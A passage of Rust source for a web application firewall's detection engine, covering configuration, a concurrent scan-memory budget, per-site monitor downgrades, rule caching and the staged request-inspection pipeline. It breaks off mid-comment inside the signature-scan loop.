//! Main WAF detection engine.
//!
//! The engine is the single entry point used by the proxy / agent crates:
//!
//! ```ignore
//! let engine = WafEngine::new(&WafEngineConfig::default());
//! let verdict = engine.inspect(&request_data);
//! match verdict.action {
//!     WafAction::Block => return forbidden(),
//!     WafAction::Challenge => return challenge_page(),
//!     _ => forward_to_origin(),
//! }
//! ```
//!
//! Internally the engine runs the multi-stage pipeline documented on
//! [`WafEngine::inspect`].

use std::collections::HashMap;
use std::net::IpAddr;
use std::str::FromStr;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Mutex, OnceLock};
use std::time::{Duration, Instant};

use pingwaf_profiler::{record_method, track_memory, Method, Module};
use serde::{Deserialize, Serialize};

use crate::normalize::ValueSource;
use crate::normalize::{normalize_request_with_host, NormalizedRequest};
use crate::rules::expression::{evaluate, EvalContext, Expression};
use crate::rules::managed::{default_managed_rules, managed_rule_category};
use crate::rules::signatures::{
    ci_backtick_interleaved, ci_chr_chain, crlf_header_injection_shaped,
    detect_deser_shape, detect_expr_injection, detect_js_call, detect_sqli,
    detect_xss, path_tautology_segment, pt_double_exec_extension,
    pt_remote_backslash_include, sqli_into_file_statement_shaped,
    sqli_tautology_statement_shaped, sqli_union_statement_shaped,
    ssrf_protocol_smuggling, tautology_sits_in_prose, xss_markup_shaped,
    xss_script_tag_shaped, xss_script_uri_html_shaped, AttackCategory,
    SignatureEngine, SignatureHit,
};
use crate::rules::{CompiledRule, RuleAction};
use crate::score::{AnomalyScorer, ScoreBreakdown, ScoreClass};
use crate::{CategorySet, StackSet, WafAction, WafLevel, WafVerdict};

/// Process-wide ceiling for memory reserved by concurrent inspections.
///
/// The individual body caps (1 MiB decompressed, 64 KiB default staging)
/// bound one request; they do not bound 100 or 1,000 concurrent requests
/// building decoded/JSON structures at once. This budget is deliberately
/// generous for normal traffic but makes the tail explicit instead of
/// letting the allocator decide. Override with
/// `PINGWAF_MAX_TOTAL_SCAN_BYTES` for a smaller host.
const DEFAULT_MAX_TOTAL_SCAN_BYTES: usize = 128 * 1024 * 1024;
const MIN_TOTAL_SCAN_BYTES: usize = 8 * 1024 * 1024;
const MAX_TOTAL_SCAN_BYTES: usize = 1024 * 1024 * 1024;

static TOTAL_SCAN_BUDGET: OnceLock<usize> = OnceLock::new();
static TOTAL_SCAN_USED: AtomicUsize = AtomicUsize::new(0);

fn max_total_scan_bytes() -> usize {
    *TOTAL_SCAN_BUDGET.get_or_init(|| {
        std::env::var("PINGWAF_MAX_TOTAL_SCAN_BYTES")
            .ok()
            .and_then(|value| value.parse::<usize>().ok())
            .unwrap_or(DEFAULT_MAX_TOTAL_SCAN_BYTES)
            .clamp(MIN_TOTAL_SCAN_BYTES, MAX_TOTAL_SCAN_BYTES)
    })
}

/// Conservative pre-allocation estimate for one inspection. The decoder and
/// normalizer can expand a body several times; the multiplier keeps the
/// reservation ahead of that. A small body reserves only a few KiB — a 1 MiB
/// floor would let ~128 tiny POSTs exhaust the default budget.
fn estimated_scan_bytes(request: &RequestData) -> usize {
    let header_bytes: usize = request
        .headers
        .iter()
        .map(|(name, value)| name.len() + value.len())
        .sum();
    // A compressed body is estimated at what it will decompress to, not at
    // its wire size: the old `wire * 8` estimate under-counted a gzip form by
    // three orders of magnitude, so a burst of tiny bodies could reserve far
    // less than the memory their decompression actually used.
    let compressed = request.headers.iter().any(|(name, value)| {
        name.eq_ignore_ascii_case("content-encoding")
            && value.split(',').any(|token| {
                matches!(
                    token.trim().to_ascii_lowercase().as_str(),
                    "gzip" | "x-gzip" | "deflate"
                )
            })
    });
    let body_bytes = request.body.as_ref().map_or(0, |body| {
        if body.is_empty() {
            return 0;
        }
        let decoded = if compressed {
            body.len()
                .saturating_mul(100)
                .min(crate::normalize::body::MAX_DECOMPRESSED_BODY)
        } else {
            body.len()
        };
        decoded.saturating_mul(8).clamp(4 * 1024, 4 * 1024 * 1024)
    });
    request
        .path
        .len()
        .saturating_add(request.query.len())
        .saturating_add(header_bytes)
        .saturating_add(body_bytes)
}

/// Appends an inspection-gap marker to the verdict note, without repeating
/// one that is already present.
fn append_inspection_note(note: &mut Option<String>, marker: &str) {
    match note {
        Some(existing) if existing.contains(marker) => {},
        Some(existing) => {
            existing.push_str("; ");
            existing.push_str(marker);
        },
        None => *note = Some(marker.to_string()),
    }
}

/// Strips control characters from attacker-influenced fragments before they
/// reach `details` (persisted as `waf_details` and rendered in the console).
/// Keeps the value readable without allowing CRLF log forging, and bounds it.
fn detail_text(value: &str) -> String {
    value
        .chars()
        .filter(|ch| !ch.is_control())
        .take(80)
        .collect()
}

struct ScanBudgetGuard(usize);

impl ScanBudgetGuard {
    fn try_acquire(bytes: usize) -> Option<Self> {
        let limit = max_total_scan_bytes();
        let bytes = bytes.min(limit);
        let mut used = TOTAL_SCAN_USED.load(Ordering::Relaxed);
        loop {
            if used.saturating_add(bytes) > limit {
                return None;
            }
            match TOTAL_SCAN_USED.compare_exchange_weak(
                used,
                used + bytes,
                Ordering::AcqRel,
                Ordering::Relaxed,
            ) {
                Ok(_) => return Some(Self(bytes)),
                Err(current) => used = current,
            }
        }
    }
}

impl Drop for ScanBudgetGuard {
    fn drop(&mut self) {
        TOTAL_SCAN_USED.fetch_sub(self.0, Ordering::AcqRel);
    }
}

/// Operating mode for the engine.
#[derive(
    Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default,
)]
#[serde(rename_all = "snake_case")]
pub enum WafMode {
    /// Engine is disabled — every request returns `Pass` immediately.
    Off,
    /// Detect and log but never block. Verdicts are downgraded from
    /// `Block`/`Challenge` to `Monitor`.
    Monitor,
    /// Full enforcement.
    #[default]
    Block,
}

/// Static configuration used to build a [`WafEngine`].
#[derive(Debug, Clone)]
pub struct WafEngineConfig {
    pub mode: WafMode,
    /// Detection level. Normal keeps the low-false-positive defaults;
    /// Strict enables the escape-decoding pass, structural EL/SSTI
    /// detection, Strict-only needles and rules, tightened sub-score gates
    /// and paranoia-level-3 rules.
    pub level: WafLevel,
    /// Backend stacks deployed behind this engine. `GENERIC` patterns and
    /// rules are always active; language-scoped ones (Java deserialization,
    /// PHP unserialize, …) load only when their stack is listed. Defaults to
    /// every stack so unconfigured deployments keep full coverage.
    pub stacks: StackSet,
    /// Aggregate-score block threshold (default 40).
    pub threshold: u32,
    /// 1 (loose) … 4 (paranoid).
    pub paranoia_level: u8,
    /// Maximum URL-decoding passes (default 3).
    pub max_decode_layers: usize,
    /// User-supplied rules; combined with managed defaults when
    /// `enable_managed_rules` is true.
    pub rules: Vec<CompiledRule>,
    pub enable_managed_rules: bool,
    /// When `true`, a Stage-1 critical hit short-circuits to an immediate
    /// Block verdict without running the rule engine.
    pub fast_path_block_on_critical: bool,
    /// Attack categories downgraded to monitor-only. Hits in these
    /// categories are still detected and scored into the aggregate (for
    /// logging / Monitor verdicts) but can never block. Empty = enforce
    /// everything.
    pub monitor_categories: CategorySet,
    /// Backend stacks downgraded to monitor-only, same semantics as
    /// `monitor_categories`. `GENERIC`-only patterns are never downgraded.
    pub monitor_stacks: StackSet,
    /// Individual managed rules (by id, e.g. `PINGWAF-1010`) downgraded to
    /// monitor-only. Same semantics as the category/stack sets but scoped to
    /// one rule; score-gate rules downgrade too (their Block verdict becomes
    /// Monitor while the hit still feeds the total score). Empty = enforce
    /// everything.
    pub monitor_managed_rules: std::collections::HashSet<String>,
    /// Built-in managed rules switched `off` by a site-level
    /// `RuleOverride` (`enabled = false`; the control plane also emits one for
    /// a built-in rule whose `mode` is `off`). Disabled rules are removed
    /// before compilation: they are never evaluated, never scored and never
    /// logged. `RuleOverride` cannot express `monitor` — that downgrade stays
    /// on `monitor_managed_rules`. Empty = keep every managed rule.
    pub disabled_managed_rules: std::collections::HashSet<String>,
    /// Custom rule ids downgraded to monitor-only: a hit feeds the anomaly
    /// score and the event log but the rule's own action never enforces.
    /// This carries the per-rule monitor switch from the control plane —
    /// unlike managed rules, a custom rule's id never starts with
    /// `PINGWAF-`, so membership here is the only downgrade source.
    pub monitor_custom_rules: std::collections::HashSet<String>,
    /// Request predicates that skip evaluation of one Stage-2 rule.
    pub rule_exceptions: HashMap<String, Vec<Expression>>,
    /// Soft wall-clock ceiling for one inspection.
    ///
    /// Deep detection stops if it is exceeded and the verdict carries
    /// `request=deadline`; the data plane treats that like a truncation
    /// (event, and a rejection under the truncation policy). It is a safety
    /// valve on top of the per-request caps, not the primary bound: a
    /// wall-clock limit makes verdicts depend on scheduler load, so on a busy
    /// host it can skip Stage-1 detection for a request that would otherwise
    /// block. The default ([`DEFAULT_INSPECTION_DEADLINE`]) is 20 ms — short
    /// enough not to fire on a healthy request, and the request that trips it
    /// is reported, never read as a clean pass. `Duration::ZERO` disables it.
    pub inspection_deadline: Duration,
}

/// Default soft deadline for one inspection.
///
/// The deadline is a safety valve on top of the per-request caps: a request
/// the engine did not finish must not read as a clean pass. It is short enough
/// to stay invisible on a healthy request and long enough not to fire on a
/// loaded host during Stage-1 detection. `Duration::ZERO` disables it.
pub const DEFAULT_INSPECTION_DEADLINE: Duration = Duration::from_millis(20);

impl Default for WafEngineConfig {
    fn default() -> Self {
        Self {
            mode: WafMode::Block,
            level: WafLevel::Normal,
            stacks: StackSet::ALL,
            threshold: 40,
            paranoia_level: 2,
            max_decode_layers: 3,
            rules: Vec::new(),
            enable_managed_rules: true,
            fast_path_block_on_critical: true,
            monitor_categories: CategorySet::EMPTY,
            monitor_stacks: StackSet::EMPTY,
            monitor_managed_rules: std::collections::HashSet::new(),
            disabled_managed_rules: std::collections::HashSet::new(),
            monitor_custom_rules: std::collections::HashSet::new(),
            rule_exceptions: HashMap::new(),
            inspection_deadline: DEFAULT_INSPECTION_DEADLINE,
        }
    }
}

/// Input data for a single inspection.
#[derive(Debug, Clone)]
pub struct RequestData {
    pub method: String,
    pub path: String,
    /// Raw query string (without the leading `?`).
    pub query: String,
    /// Header pairs in wire order; names will be lower-cased internally.
    pub headers: Vec<(String, String)>,
    /// Effective request host, resolved by the site router (URI authority
    /// first, then the `Host` header). HTTP/2 keeps the authority in the URI
    /// rather than in the header list, so the WAF must receive this separately.
    pub host: String,
    pub body: Option<bytes::Bytes>,
    pub client_ip: String,
    /// Optional GeoIP country code (ISO-3166 alpha-2).
    pub country_code: Option<String>,
    /// `"http"` or `"https"`.
    pub scheme: String,
    /// Wire protocol, e.g. `"HTTP/1.1"` or `"HTTP/2.0"`.
    pub protocol: String,
}

impl RequestData {
    pub fn new(method: impl Into<String>, path: impl Into<String>) -> Self {
        Self {
            method: method.into(),
            path: path.into(),
            query: String::new(),
            headers: Vec::new(),
            host: String::new(),
            body: None,
            client_ip: String::new(),
            country_code: None,
            scheme: "http".into(),
            protocol: "HTTP/1.1".into(),
        }
    }
}

/// The part of the request a hit was found in, as reported to the event log
/// (D17). Coarser than [`ValueSource`]: a cookie is a header on the wire and
/// an event reader asks "where did it land?", not which parser split it, so
/// `QueryParam` and `Cookie` collapse into `Query`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Surface {
    Query,
    Header,
    Body,
    Path,
}

impl Surface {
    /// Stable wire name used in `waf_details` (`surface=` / `surfaces=`).
    pub fn as_str(self) -> &'static str {
        match self {
            Surface::Query => "query",
            Surface::Header => "header",
            Surface::Body => "body",
            Surface::Path => "path",
        }
    }

    fn of(source: ValueSource) -> Self {
        match source {
            ValueSource::QueryParam | ValueSource::Cookie => Surface::Query,
            ValueSource::Header => Surface::Header,
            ValueSource::Body => Surface::Body,
            ValueSource::Path => Surface::Path,
        }
    }
}

/// First surface to report for a verdict, in reading order. `None` only when
/// nothing was recorded (a pure Stage-2 rule match on request metadata the
/// Stage-1 values do not cover), in which case no marker is emitted.
fn first_surface(surfaces: &[Surface]) -> Option<Surface> {
    [
        Surface::Query,
        Surface::Header,
        Surface::Body,
        Surface::Path,
    ]
    .into_iter()
    .find(|candidate| surfaces.contains(candidate))
}

/// `[query]` / `[query,body]` marker for the verdict details. The surfaces are
/// fixed vocabulary words — never request content — so the marker cannot leak
/// data or rule internals.
fn surfaces_marker(surfaces: &[Surface]) -> Option<String> {
    let mut unique: Vec<Surface> = surfaces.to_vec();
    unique.sort_unstable();
    unique.dedup();
    if unique.is_empty() {
        return None;
    }
    let names: Vec<&str> = unique.iter().map(|s| s.as_str()).collect();
    Some(format!("[{}]", names.join(",")))
}

/// Deferred Stage-1 hit record. Scoring happens inline while the value is
/// hot, but the human-readable strings are only materialized when the verdict
/// turns out to be something other than a clean pass — the overwhelmingly
/// common case pays zero formatting cost.
enum HitRec<'a> {
    /// Aho-Corasick signature hit; metadata resolved through the engine's
    /// pattern table at string-build time.
    Sig {
        pattern: u32,
        severity: u8,
        source: &'static str,
        name: &'a str,
        /// Downgraded to monitor-only by the per-site monitor sets.
        monitored: bool,
    },
    /// libinjection-style detector hit. The severity is applied to the
    /// scorer inline; the record only carries what string-building needs.
    Lib {
        kind: &'static str,
        fingerprint: String,
        source: &'static str,
        name: &'a str,
        monitored: bool,
    },
    /// Structural expression-injection hit (Strict level only).
    Expr {
        container: &'static str,
        source: &'static str,
        name: &'a str,
        monitored: bool,
    },
}

/// Name of an enforcement action as it appears in verdict details. Mirrors
/// `WafAction` without widening the crate's public API.
fn enforce_action_str(action: WafAction) -> &'static str {
    match action {
        WafAction::Pass => "pass",
        WafAction::Monitor => "monitor",
        WafAction::Block => "block",
        WafAction::Challenge => "challenge",
    }
}

/// A Stage-2 rule match, recorded by reference and stringified only when the
/// verdict needs details.
struct RuleRec<'a> {
    id: &'a str,
    name: &'a str,
    action: RuleAction,
    severity: u8,
    monitored: bool,
}

/// Multi-stage WAF detection engine. Clone is intentionally not derived —
/// share an `Arc<WafEngine>` instead so the Aho-Corasick automaton stays put.
/// Immutable per-profile WAF material shared by every site with the same
/// detection level and stack set. The Aho-Corasick automaton and the compiled
/// managed rules are identical across those sites; only custom rules and
/// overrides differ.
type ManagedRules = Arc<[Arc<CompiledRule>]>;
type RulesCache = Mutex<HashMap<WafLevel, ManagedRules>>;
type BaseCache = Mutex<HashMap<(WafLevel, StackSet), Arc<WafBase>>>;

struct WafBase {
    signatures: Arc<SignatureEngine>,
    managed_rules: ManagedRules,
}

fn managed_rules(level: WafLevel) -> ManagedRules {
    static RULES: OnceLock<RulesCache> = OnceLock::new();
    let cache = RULES.get_or_init(|| Mutex::new(HashMap::new()));
    let mut cache = cache
        .lock()
        .unwrap_or_else(|poisoned| poisoned.into_inner());
    if let Some(rules) = cache.get(&level) {
        return Arc::clone(rules);
    }
    let rules: Arc<[Arc<CompiledRule>]> = default_managed_rules(level)
        .into_iter()
        .map(Arc::new)
        .collect::<Vec<_>>()
        .into();
    cache.insert(level, Arc::clone(&rules));
    rules
}

impl WafBase {
    fn new(level: WafLevel, stacks: StackSet, shared_rules: bool) -> Self {
        let managed_rules = if shared_rules {
            managed_rules(level)
        } else {
            default_managed_rules(level)
                .into_iter()
                .map(Arc::new)
                .collect::<Vec<_>>()
                .into()
        };
        Self {
            signatures: Arc::new(SignatureEngine::for_profile(level, stacks)),
            managed_rules,
        }
    }
}

fn waf_base(level: WafLevel, stacks: StackSet) -> Arc<WafBase> {
    static BASES: OnceLock<BaseCache> = OnceLock::new();
    let registry = BASES.get_or_init(|| Mutex::new(HashMap::new()));
    let mut registry = registry
        .lock()
        .unwrap_or_else(|poisoned| poisoned.into_inner());
    if let Some(base) = registry.get(&(level, stacks)) {
        return Arc::clone(base);
    }
    let base = Arc::new(WafBase::new(level, stacks, true));
    registry.insert((level, stacks), Arc::clone(&base));
    base
}

pub struct WafEngine {
    signatures: Arc<SignatureEngine>,
    rules: Vec<Arc<CompiledRule>>,
    scorer: AnomalyScorer,
    mode: WafMode,
    level: WafLevel,
    stacks: StackSet,
    max_decode_layers: usize,
    fast_path_block_on_critical: bool,
    monitor_categories: CategorySet,
    monitor_stacks: StackSet,
    monitor_managed_rules: std::collections::HashSet<String>,
    monitor_custom_rules: std::collections::HashSet<String>,
    rule_exceptions: HashMap<String, Vec<Expression>>,
    inspection_deadline: Duration,
    /// Categories covered by a managed rule on the per-rule monitor switch.
    ///
    /// The stage-1 critical fast path cannot tell which managed rule a
    /// signature hit will feed, so it uses this set: a monitored rule may
    /// suppress the fast path for the category it belongs to, and only that
    /// category. The previous shape disabled the fast path for every family
    /// as soon as any managed rule was monitored, which silently downgraded
    /// command injection / path traversal / SSRF / deserialization to
    /// monitor-only (2026-11-13 audit, P1).
    fast_path_monitored: CategorySet,
}

impl std::fmt::Debug for WafEngine {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("WafEngine")
            .field("mode", &self.mode)
            .field("level", &self.level)
            .field("stacks", &self.stacks.bits())
            .field("rule_count", &self.rules.len())
            .field("signature_count", &self.signatures.pattern_count())
            .field("scorer", &self.scorer)
            .finish()
    }
}

impl Default for WafEngine {
    fn default() -> Self {
        Self::new(&WafEngineConfig::default())
    }
}

/// The rules behind one verdict: every recorded hit, plus the id of the rule
/// that actually forced a block or challenge when that differs from the
/// detection signature (L3-006).
struct RuleHits {
    matched: Vec<String>,
    enforced: Option<String>,
}

impl WafEngine {
    pub fn new(config: &WafEngineConfig) -> Self {
        Self::build(config, true)
    }

    /// Build a legacy, non-shared engine. Used only by the scale benchmark;
    /// production callers must use [`WafEngine::new`] so sites with the same
    /// profile share the automaton and managed rules.
    #[doc(hidden)]
    pub fn new_unshared(config: &WafEngineConfig) -> Self {
        Self::build(config, false)
    }

    fn build(config: &WafEngineConfig, shared: bool) -> Self {
        let base = if shared {
            waf_base(config.level, config.stacks)
        } else {
            Arc::new(WafBase::new(config.level, config.stacks, false))
        };
        let mut rules =
            Vec::with_capacity(base.managed_rules.len() + config.rules.len());
        if config.enable_managed_rules {
            rules.extend(
                base.managed_rules
                    .iter()
                    .filter(|r| {
                        !config.disabled_managed_rules.contains(r.id.as_ref())
                    })
                    .cloned(),
            );
        }
        // Site-level `RuleOverride` off: the rule is not compiled, not
        // evaluated and never produces an event or score. Removal happens
        // before any request ever sees the engine, so `rule_monitored` does
        // not need an off branch. Custom rules cannot match the
        // `PINGWAF-` guard and are left untouched.
        rules.extend(config.rules.iter().cloned().map(Arc::new));

        let mut fast_path_monitored = CategorySet::EMPTY;
        for rule in &rules {
            if !config.monitor_managed_rules.contains(rule.id.as_ref()) {
                continue;
            }
            if let Some(category) = managed_rule_category(rule) {
                fast_path_monitored = fast_path_monitored
                    .union(CategorySet::from_category(category));
            }
        }

        Self {
            signatures: Arc::clone(&base.signatures),
            rules,
            scorer: AnomalyScorer::new(config.threshold, config.paranoia_level),
            mode: config.mode,
            level: config.level,
            stacks: config.stacks,
            max_decode_layers: config.max_decode_layers.clamp(1, 5),
            fast_path_block_on_critical: config.fast_path_block_on_critical,
            monitor_categories: config.monitor_categories,
            monitor_stacks: config.monitor_stacks,
            monitor_managed_rules: config.monitor_managed_rules.clone(),
            monitor_custom_rules: config.monitor_custom_rules.clone(),
            rule_exceptions: config.rule_exceptions.clone(),
            inspection_deadline: config.inspection_deadline,
            fast_path_monitored,
        }
    }

    /// `true` when a Stage-1 hit in `category` / `stack` is downgraded to
    /// monitor-only by the per-site monitor sets. `GENERIC`-only stacks are
    /// never stack-downgraded — a language-agnostic payload cannot be
    /// attributed to a disabled backend.
    fn hit_monitored(&self, category: AttackCategory, stack: StackSet) -> bool {
        if self.monitor_categories.contains_category(category) {
            return true;
        }
        let scoped = stack.except_generic();
        !scoped.is_empty() && self.monitor_stacks.intersects(scoped)
    }

    /// Records a Stage-1 critical hit unless its category is suppressed by
    /// the per-rule monitor switch.
    ///
    /// `critical_hit` gates the critical fast path. A monitored managed rule
    /// may only suppress the category it belongs to: monitoring one noisy
    /// SQLi rule must not disable the fast path for command injection.
    fn note_critical_hit(
        &self,
        category: AttackCategory,
        monitored: bool,
        critical_hit: &mut bool,
    ) {
        if monitored || self.fast_path_monitored.contains_category(category) {
            return;
        }
        *critical_hit = true;
    }

    /// `true` when a Stage-2 rule is downgraded to monitor-only. Managed
    /// rules downgrade through the category/stack/per-rule sets; custom
    /// rules only through the explicit per-rule monitor set (the control
    /// plane's per-rule monitor switch), never implicitly.
    fn rule_monitored(&self, rule: &CompiledRule) -> bool {
        if !rule.id.starts_with("PINGWAF-") {
            return self.monitor_custom_rules.contains(rule.id.as_ref());
        }
        if self.monitor_managed_rules.contains(rule.id.as_ref()) {
            return true;
        }
        match managed_rule_category(rule) {
            Some(category) => {
                self.monitor_categories.contains_category(category)
                    || (rule.stacks.except_generic().bits() != 0
                        && self.monitor_stacks.intersects(rule.stacks))
            },
            None => false,
        }
    }

    /// Paranoia level actually used for rule gating. The Strict level implies
    /// at least PL3, so the size/empty-UA rules activate without the operator
    /// having to touch the knob.
    fn effective_paranoia(&self) -> u8 {
        if self.level.is_strict() {
            self.scorer.paranoia_level.max(3)
        } else {
            self.scorer.paranoia_level
        }
    }

    /// Hot-reload the user rule set. Managed defaults are preserved.
    pub fn update_rules(&mut self, user_rules: Vec<CompiledRule>) {
        let managed: Vec<Arc<CompiledRule>> = self
            .rules
            .drain(..)
            .filter(|r| r.id.starts_with("PINGWAF-"))
            .collect();
        self.rules = managed;
        self.rules.extend(user_rules.into_iter().map(Arc::new));
    }

    /// Replace the entire rule set, including managed defaults.
    pub fn replace_all_rules(&mut self, rules: Vec<CompiledRule>) {
        self.rules = rules.into_iter().map(Arc::new).collect();
    }

    pub fn set_mode(&mut self, mode: WafMode) {
        self.mode = mode;
    }

    pub fn mode(&self) -> WafMode {
        self.mode
    }

    pub fn set_threshold(&mut self, threshold: u32) {
        self.scorer.threshold = threshold.max(1);
    }

    pub fn set_paranoia_level(&mut self, level: u8) {
        self.scorer.paranoia_level = level.clamp(1, 4);
    }

    pub fn rule_count(&self) -> usize {
        self.rules.len()
    }

    /// Configured name of the rule with `id`, for event attribution.
    ///
    /// Linear over the engine's rule set; only called when a verdict produces
    /// a security event, never on the clean-pass path. This replaces the
    /// per-site `id -> name` map the plugin used to keep: the engine already
    /// holds every rule (including the managed ones), so the map was a second
    /// copy of the same strings for each site.
    pub fn rule_name(&self, id: &str) -> Option<&str> {
        // Managed rules are excluded on purpose: the plugin's old per-site
        // map only covered custom rules, and the event's `rule_name` for a
        // managed-rule hit is empty by contract. Keep that behaviour so the
        // access/security event payload does not change.
        self.rules
            .iter()
            .find(|rule| {
                rule.id.as_ref() == id && !rule.id.starts_with("PINGWAF-")
            })
            .map(|rule| rule.name.as_ref())
    }

    /// Main inspection entry point.
    ///
    /// Pipeline:
    /// 1. Normalize the request (URL multi-decode, HTML entity decode, path
    ///    collapse, query/cookie split; escape-sequence decoding at Strict).
    /// 2. Stage 1 — Aho-Corasick signature scan + libinjection SQLi/XSS over
    ///    every decoded value. Each hit feeds the anomaly scorer. Referer /
    ///    User-Agent hits in the reflected families (SQLi / XSS / RCE) are
    ///    demoted to weak signals; the Strict level promotes the
    ///    high-confidence injection families to critical and adds structural
    ///    expression-injection detection.
    /// 3. If `fast_path_block_on_critical` and a critical hit landed,
    ///    short-circuit to a Block verdict without running Stage 2.
    /// 4. Stage 2 — evaluate compiled rules against an [`EvalContext`] that
    ///    already exposes the Stage-1 sub-scores. Allow actions short-circuit
    ///    the rest of the rule set.
    /// 5. Combine the aggregate score with the engine threshold and mode to
    ///    pick the final action. Hit strings are only materialized when the
    ///    verdict is something other than a clean pass, so the happy path
    ///    pays zero formatting cost.
    ///
    /// Under `WafMode::Monitor` a `Block`/`Challenge` verdict is downgraded to
    /// `Monitor` — that behaviour is the whole point of the mode. The verdict
    /// keeps the *original* action visible in `details`
    /// (`downgraded=true would_enforce=block cause=site-mode-monitor`) so the
    /// event log distinguishes "a block rule was suppressed" from "a rule
    /// configured to log fired".
    pub fn inspect(&self, request: &RequestData) -> WafVerdict {
        self.inspect_with_crs(request, None)
    }

    /// The same normalization and scan budget apply to the optional CRS.
    /// A local Allow wins, and the caller can only lower the site's mode.
    pub fn inspect_with_crs(
        &self,
        request: &RequestData,
        crs: Option<(&crate::crs::Crs, bool)>,
    ) -> WafVerdict {
        if self.mode == WafMode::Off {
            return WafVerdict::pass();
        }

        // Reserve before normalization: this is the point where decoded and
        // JSON structures are built, and where a concurrent fan-out can
        // otherwise exceed the per-request caps by orders of magnitude.
        //
        // An exhausted budget must never fail closed: one burst of cheap
        // requests would otherwise switch the whole deployment to "block
        // everything". Skip the body instead, keep scanning the headers/URL,
        // and mark the verdict so the gap is visible.
        match ScanBudgetGuard::try_acquire(estimated_scan_bytes(request)) {
            Some(_scan_budget) => self.inspect_reserved(request, crs),
            None => self.inspect_without_body(request, crs),
        }
    }

    /// Inspects `request` with the body removed, after the scan budget was
    /// found exhausted. Header/URL/query rules still apply; the skipped body
    /// is recorded in the verdict instead of turning into a global Block.
    fn inspect_without_body(
        &self,
        request: &RequestData,
        crs: Option<(&crate::crs::Crs, bool)>,
    ) -> WafVerdict {
        let mut stripped = request.clone();
        stripped.body = None;
        let mut verdict = self.inspect_reserved(&stripped, crs);
        verdict
            .matched_rules
            .push("scan_budget_body_skipped".to_string());
        if !verdict.details.is_empty() {
            verdict.details.push_str("; ");
        }
        verdict
            .details
            .push_str("body skipped: concurrent scan budget exhausted");
        verdict
    }

    /// Inspects `request` with the scan budget already reserved by [`inspect`].
    fn inspect_reserved(
        &self,
        request: &RequestData,
        crs: Option<(&crate::crs::Crs, bool)>,
    ) -> WafVerdict {
        if self.mode == WafMode::Off {
            return WafVerdict::pass();
        }

        let normalize_started = Instant::now();
        let normalized = normalize_request_with_host(
            &request.method,
            &request.path,
            &request.query,
            &request.headers,
            request.body.as_deref(),
            self.max_decode_layers,
            self.level.is_strict(),
            (!request.host.is_empty()).then_some(request.host.as_str()),
        );
        record_method(
            Method::WafNormalize,
            normalize_started.elapsed().as_nanos() as u64,
        );
        // Kept for the verdict: a body that was only partly inspected must
        // not read as a clean pass in the event stream. Normalization
        // truncations (query/form/value/body caps) are folded into the same
        // note so the data plane can reject a padded request in strict mode.
        let mut inspection_note = normalized.body_inspection.detail();
        if let Some(note) = normalized.truncation.detail() {
            match inspection_note.as_mut() {
                Some(existing) => {
                    existing.push_str("; ");
                    existing.push_str(&note);
                },
                None => inspection_note = Some(note),
            }
        }
        // The decoded values are the biggest structure the inspection builds;
        // report what they hold for as long as this inspection owns them.
        let decoded_bytes: usize = normalized
            .decoded_values
            .iter()
            .map(|value| value.decoded.len())
            .sum();
        let _normalized_memory =
            track_memory(Module::WafNormalize, decoded_bytes as u64);
        let paranoia = self.effective_paranoia();

        let mut breakdown = ScoreBreakdown::clean();
        let mut recs: Vec<HitRec> = Vec::new();
        // Every surface a recorded hit came from, in first-seen order; the
        // verdict details name the first one and aggregate the rest (D17).
        let mut surfaces: Vec<Surface> = Vec::new();
        let mut critical_hit = false;
        // Soft per-request deadline: a safety valve for pathological inputs
        // that still fit the per-request caps. Exceeding it stops deep
        // detection and marks the verdict, never silently passes.
        let inspection_deadline = (!self.inspection_deadline.is_zero())
            .then(|| Instant::now() + self.inspection_deadline);
        let mut deadline_hit = false;

        // Reused scan buffers: a full request costs one allocation here
        // instead of one per inspected value.
        let mut hits: Vec<SignatureHit> = Vec::new();
        let mut seen: Vec<u32> = Vec::new();

        // ----- Stage 1: signatures + libinjection over every decoded value -----
        let stage1_started = Instant::now();
        for (index, value) in normalized.decoded_values.iter().enumerate() {
            // Checking every 16 values keeps the clock read off the hot path
            // while still bounding the overrun to a few values.
            if index % 16 == 0
                && inspection_deadline
                    .is_some_and(|deadline| Instant::now() >= deadline)
            {
                deadline_hit = true;
                break;
            }
            let needle = value.decoded.as_ref();
            if needle.is_empty() {
                continue;
            }
            // Reflected display metadata (Referer / User-Agent) is not an
            // execution surface the way query/body/cookie values are: real
            // SQLi lands in fields the backend feeds to an interpreter,
            // while a Referer quoting "union select" is overwhelmingly
            // search-result noise. Demote those two headers to weak signals
            // for the reflected families — structural backend-parsing
            // families (Log4Shell, XXE, deserialization) keep full severity
            // because a JVM parses *every* header it receives.
            let is_meta_header = value.source == ValueSource::Header
                && (value.name.eq_ignore_ascii_case("referer")
                    || value.name.eq_ignore_ascii_case("user-agent"))
                && !xss_markup_shaped(needle);

            self.signatures.scan_into(needle, &mut hits, &mut seen);
            // A CRLF hit is only response-splitting material on its own
            // surface shape; on strict it also escalates when the same value
            // carries an injection-family companion — that combination is
            // real CRLF-injection traffic (command / traversal / SSRF
            // payload smuggled past the line break), while multi-line log
            // or telemetry text has none.
            let injection_company = self.level.is_strict()
                && hits.iter().any(|h| {
                    matches!(
                        h.category,
                        AttackCategory::CommandInjection
                            | AttackCategory::PathTraversal
                            | AttackCategory::Deserialization
                            | AttackCategory::Ssrf
                    )
                });
            for hit in &hits {
                let mut severity = hit.severity;
                let mut critical = severity >= 5;
                // Per-site monitor downgrade: hits in monitored categories /
                // stacks keep scoring into the aggregate but never into the
                // blocking subset, and never trip the critical fast path.
                let monitored = self.hit_monitored(
                    hit.category,
                    self.signatures.pattern(hit.pattern).stack,
                );
                let reflected_family = matches!(
                    hit.category,
                    AttackCategory::SqlInjection
                        | AttackCategory::Xss
                        | AttackCategory::CommandInjection
                );
                // Weak signals still feed the family sub-scores (three
                // distinct weak features crossing a gate is the P0-tested
                // blocking path for payloads reflected into Referer/UA),
                // but at demoted severity so a single value cannot one-shot.
                let pid = self.signatures.pattern_id(hit.pattern);
                // A script-URI inside a body value without tag structure is
                // collected markup — beacons re-serialize DOM attributes
                // ("javascript: void(0)") verbatim as JSON, and the JSON
                // unpacking surfaces them as plain `href` members. It is
                // skipped entirely (zero score, like the SQL search-phrase
                // rule): mirrors across blob and unpacked members must not
                // pile weak features onto the XSS family gate. On
